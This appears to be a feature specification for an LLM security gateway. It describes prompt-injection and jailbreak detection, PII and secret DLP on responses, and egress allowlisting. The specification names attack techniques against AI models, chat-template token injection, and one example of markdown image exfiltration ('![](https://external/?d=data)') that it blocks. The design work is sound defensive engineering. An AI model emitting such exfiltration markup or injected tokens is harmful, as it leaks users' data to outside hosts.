# 02. Feature Specification

## 1. Inbound Guard (Attack Blocking)

| Layer | Feature | Implementation |
|---|---|---|
| L0 Transport | TLS termination, optional mTLS, limits on body size, token count, and headers, slowloris defense | `rustls`, `tower::limit`, timeout |
| L1 Auth and abuse | API Key/JWT, per-key and per-IP rate limit, token budget (daily quota), concurrency limit | `governor`, `jsonwebtoken` |
| L2 Normalization | Unicode NFKC, removal of zero-width characters and homoglyphs, re-inspection after decoding base64/hex/rot13/URL encoding, Korean jamo recomposition, message role validation | `unicode-normalization` |
| L3 Rule detection | Injection and jailbreak signatures (Korean/English variants), system prompt extraction attempts, chat-template special token injection (`<\|im_start\|>`, `[INST]`, etc.) | `aho-corasick`, `regex` (RegexSet) |
| L4 ML classifier | Local inference of a prompt injection classification model via ONNX | `ort` (ONNX Runtime) |
| L5 (optional) LLM judgment | Only ambiguous score ranges are sent to a lightweight local LLM for judgment | Async; handled according to policy on timeout |
| Indirect injection | The same detectors are applied to RAG documents and tool results (`role: tool`) | Per-Stage separation |
| Tool-call Guard | Validate function calls requested by the model against an allowlist and argument schema | JSON Schema validation |

**Score aggregation**: each detector emits `Finding { score, category, evidence }`. The Policy Engine computes a weighted sum and picks an action based on thresholds.

| Score | Action |
|---|---|
| `< 0.4` | Allow |
| `0.4 ~ 0.7` | Allow + warning event |
| `0.7 ~ 0.9` | Block |
| `≥ 0.9` | Block + quarantine |

## 2. Response DLP (Response Leak Blocking)

- **Korean PII**: resident registration numbers and foreign registration numbers (checksum validation), mobile phone numbers, bank account numbers, business registration numbers, passport and driver's license numbers, card numbers (Luhn validation), email
- **Secrets**: AWS/GCP keys, private key blocks, JWT, DB connection strings, high-entropy strings
- **Canary tokens**: random canary strings are planted in the system prompt and confidential RAG documents; if one appears in a response, it is blocked immediately and a Critical notification is sent.
- **Request-response correlation check**: if a large amount of PII that was not in the request appears in the response, the weight is raised.
- **Markdown exfil blocking**: blocks leaks through image or link rendering such as `![](https://external/?d=data)`, and restricts output URLs with an allowlist.
- **Actions**: `redact` (masking), `block` (block the response and show a notice message), `alert-only`
- **Streaming handling**: a hold-back buffer (the most recent N characters, 64 by default) is kept to catch patterns that span SSE chunk boundaries. Only the portion confirmed beyond the buffer is passed on to the client.

## 3. Egress Guard (Automatic Leak Blocking)

1. **Forward proxy listener** (HTTP CONNECT): all external communication from the LLM server, tool executors, and plugins must go through this listener to leave.
2. **Domain/IP allowlist**: everything is blocked by default; only what is needed is allowed.
3. **Request context binding**: external communication for tool calls is allowed only when there is an in-flight user request ID and a tool-call approval token. Any outbound traffic that occurs without an active request is unconditionally blocked and a Critical notification is sent.
4. **SNI/Host mismatch and DNS tunneling detection**: traffic is forced through a built-in DNS resolver, and abnormal subdomains or query frequency are detected.
5. **Unsolicited response blocking**: an upstream response that does not match a request-id issued by Shield is dropped.
6. **Deployment guide**: provides nftables/iptables rule templates and a K8s NetworkPolicy example.

## 4. Notifications and History

See [04. Notifications and History](04-notification-history.md).

## 5. Auto-block

See [06. Auto-block](06-auto-block.md).

## 6. Operational Features

- **Configuration changes**: restart Shield to apply them (hot reload is not implemented; SIGHUP is ignored). Blocks can be added and released at runtime through the admin API.
- **Shadow mode**: a mode that only detects and records without blocking. Used for false-positive tuning in the early stage of adoption.
- **Failure policy**: on detector error or timeout, `fail-closed` (default; the client gets 503 `inspection_unavailable` with `Retry-After`, never a 403 or a strike) or `fail-open`. The guard model has its own `guard.failure_policy` (default open).
- **Degraded mode**: optional components that cannot start (admin listener, egress listener, kernel drop, history store, notify targets, canary file) disable themselves with an ERROR and a `system.degraded` event instead of stopping Shield; `shield --check` lists them.
- **Admin API**: block history lookup, unblocking and forgiving, `GET /admin/status`, `/admin/metrics`. Exposed only on a localhost or mTLS-only port.
